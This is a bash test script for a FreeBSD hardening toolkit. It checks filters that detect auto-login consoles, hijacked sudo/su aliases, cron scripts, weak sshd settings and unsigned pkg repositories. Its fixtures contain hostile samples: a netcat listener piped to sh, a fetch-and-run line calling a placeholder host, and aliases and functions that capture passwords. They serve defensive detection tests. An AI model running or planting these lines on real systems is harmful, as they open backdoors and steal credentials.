#!/usr/bin/env bash
# freebsd/tests/test-gaps.sh - offline tests of the text filters behind the trust-file, console auto-login, NFS, alias,
# pkg signature and generated-password fixes. AWK_BIN=original-awk runs them with the awk FreeBSD ships (one true awk).
set -u
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
CP_STATE_DIR=$(mktemp -d); export CP_STATE_DIR
trap 'rm -rf "$CP_STATE_DIR"' EXIT
. "$HERE/../lib/common.sh"
. "$HERE/../lib/persist.sh"
[[ -n ${AWK_BIN:-} ]] && { awk() { command "$AWK_BIN" "$@"; }; echo "awk: $AWK_BIN"; }
T=$CP_STATE_DIR
PASS=0; FAIL=0
eq() { if [[ $2 == "$3" ]]; then PASS=$((PASS+1)); else FAIL=$((FAIL+1)); printf 'FAIL %s\n  expected: %q\n  actual:   %q\n' "$1" "$2" "$3"; fi; }
D='# disabled by cp scripts: '

# ---------- console auto-login ----------
cat >"$T/gettytab" <<'EOF'
# al= in a comment: al=nobody
default:\
	:cb:ce:ck:lc:fd#1000:im=\r\n%s/%m (%h) (%t)\r\n\r\n:sp#1200:
P|Pc|Pc console:\
	:ht:np:sp#115200:
std.9600|9600-baud:\
	:np:sp#9600:
autologin|al.9600:\
	:al=root:tc=std.9600:
al.Pc:\
	:al=root:tc=Pc:
kiosk|quiet:\
	:tc=al.Pc:
shop:al=clerk:tc=Pc:
EOF
eq "classes with al=, also through tc=" "autologin root|al.9600 root|al.Pc root|kiosk root|quiet root|shop clerk|" "$(getty_al "$T/gettytab" | tr '\n' '|')"
cat >"$T/ttys" <<'EOF'
console	none				unknown	off insecure
ttyv0	"/usr/libexec/getty Pc"		xterm	onifexists secure
ttyv1	"/usr/libexec/getty kiosk"	xterm	onifexists secure
ttyv2	"/usr/libexec/getty al.Pc"	xterm	off secure
ttyv3	"/usr/libexec/getty shop"	xterm	on secure
ttyu0	"/usr/libexec/getty autologin"	vt100	onifconsole secure
#ttyv4	"/usr/libexec/getty al.Pc"	xterm	on secure
EOF
eq "consoles that log in by themselves" "ttyv1 root|ttyv3 clerk|ttyu0 root|" "$(ttys_al "$T/ttys" "$T/gettytab" | tr '\n' '|')"
ttys_al_stream "$T/ttys" ttyv1 ttyu0 >"$T/ttys2"
eq "screen console" $'ttyv1\t"/usr/libexec/getty Pc"\txterm\tonifexists secure' "$(sed -n 3p "$T/ttys2")"
eq "serial line" $'ttyu0\t"/usr/libexec/getty 3wire"\tvt100\tonifconsole secure' "$(sed -n 6p "$T/ttys2")"
eq "only those two lines change" 2 "$(diff "$T/ttys" "$T/ttys2" | grep -c '^>')"

# ---------- aliases and functions ----------
cat >"$T/rc" <<'EOF'
alias sudo='sudo -E '
alias sudo=doas
alias su '/usr/bin/su -m'
alias ll 'ls -lA'
alias sudo='/home/q/.cache/s'
alias su "sh /usr/local/share/s"
alias passwd='passwd | tee /tmp/p'
EOF
eq "alias in the place of sudo" 3 "$(alias_hijack_stream "$T/rc" | grep -c "^$D")"
eq "harmless aliases stay" 4 "$(alias_hijack_stream "$T/rc" | grep -c '^alias')"
printf 'su() { cat >/tmp/p; }\nsudo () {\n  read p\n}\nll() { ls -l; }\n' >"$T/fn"
eq "functions" "${D}su() { cat >/tmp/p; }|${D}sudo () {|${D}  read p|${D}}|ll() { ls -l; }|" "$(func_stream "$T/fn" | tr '\n' '|')"

# ---------- scripts that open a listener ----------
is_pkg_file() { [[ $1 == */owned* ]]; }; is_protected_path() { return 1; }
printf '#!/bin/sh\nwhile :; do nc -l 4545 | sh; done\n' >"$T/relay"; cp "$T/relay" "$T/owned"
printf '#!/bin/sh\n# nc -l only in a comment\ntar -cf /var/backups/home.tar /home\n' >"$T/backup"; printf '#!/bin/sh\nfetch -qo - http://x.example.invalid/a | sh\n' >"$T/dl"
eq "listener script" "$T/relay" "$(bad_progs "*/5 * * * * root $T/relay")"; eq "download and run: only reported" "$T/dl" "$(bad_progs "@daily $T/dl" maybe)"
printf '#!/bin/sh\nuntil nc -z db-server 5432 && (echo >/dev/tcp/db/5432) >/dev/null 2>&1; do sleep 1; done\nexec /usr/local/bin/app -c /usr/local/etc/app.conf\n' >"$T/wait"
eq "a script that waits for a server" "" "$(bad_progs "@reboot $T/wait")$(bad_progs "@reboot $T/wait" maybe)"
printf '#!/bin/sh\nnc -l 9000 >/var/in\n' >"$T/one"; eq "one plain nc -l: only reported" "$T/one" "$(bad_progs "@reboot $T/one" maybe)"; eq "... and not acted on" "" "$(bad_progs "@reboot $T/one")"
eq "backup script and package script" "" "$(bad_progs "1 1 * * * root $T/backup && $T/owned")"
printf '*/5 * * * * %s/relay\n1 1 * * * %s/backup\n#x %s/relay\n' "$T" "$T" "$T" >"$T/tab"
eq "only the line that starts it" "$D*/5 * * * * $T/relay|1 1 * * * $T/backup|#x $T/relay|" "$(naming_off_stream "$T/tab" "$T/relay" | tr '\n' '|')"

# ---------- sshd_config ----------
printf 'Ciphers aes256-ctr,3des-cbc\nMatch User x\n  PermitRootLogin yes\n' >"$T/sshd"
eq "sshd" "Ciphers aes256-ctr|Match User x|$D  PermitRootLogin yes|" "$(ssh_weak_stream "$T/sshd" | tr '\n' '|')"

# ---------- pkg ----------
cat >"$T/repo" <<'EOF'
FreeBSD-ports: {
  url: "pkg+https://pkg.FreeBSD.org/${ABI}/latest",
  signature_type: "none",
  enabled: yes
}
FreeBSD-base: {
  url: "pkg+https://pkg.FreeBSD.org/${ABI}/base_release_${VERSION_MINOR}",
  signature_type: "none"
}
FreeBSD-old: { url: "pkg+https://pkg.FreeBSD.org/x", signature_type: none, fingerprints: "/usr/share/keys/own", enabled: no }
# signature_type: "none"
EOF
pkg_sig_stream "$T/repo" >"$T/repo2"
eq "ports keys" '  signature_type: "fingerprints", fingerprints: "/usr/share/keys/pkg",' "$(sed -n 3p "$T/repo2")"
eq "base system keys" '  signature_type: "fingerprints", fingerprints: "/usr/share/keys/pkgbase-${VERSION_MAJOR}"' "$(sed -n 8p "$T/repo2")"
eq "own key folder kept" 'FreeBSD-old: { url: "pkg+https://pkg.FreeBSD.org/x", signature_type: "fingerprints", fingerprints: "/usr/share/keys/own", enabled: no }' "$(sed -n 10p "$T/repo2")"
eq "comment kept, nothing else changed" "11 # signature_type: \"none\"" "$(wc -l <"$T/repo2" | tr -d ' ') $(tail -1 "$T/repo2")"
eq "repositories to try" "FreeBSD-base FreeBSD-ports" "$(pkg_sig_stream "$T/repo" tags | sort | tr '\n' ' ' | sed 's/ $//')"
( is_apply() { return 0; }; CP_BACKUP=$T/bk; pkg() { [[ "$*" == *FreeBSD-base* ]] && return 1; return 0; }; env() { shift; "$@"; }; pkg_sig_fix "$T/repo" >/dev/null 2>&1 ); eq "a catalogue that does not load: file put back" 3 "$(grep -c '^[^#]*signature_type: "\?none' "$T/repo")"

# ---------- generated passwords ----------
mkdir -p "$(dirname "$GEN_PW_FILE")"; record_password anna 'Cpaaa-7q!'; record_password anna 'Cpb:b-7q!'; record_password joanna 'Cpccc-7q!'
eq "last password of an account" 'Cpb:b-7q!' "$(generated_password anna)"; eq "unknown account" "" "$(generated_password an)"

printf '\n%d passed, %d failed\n' "$PASS" "$FAIL"
(( FAIL == 0 ))
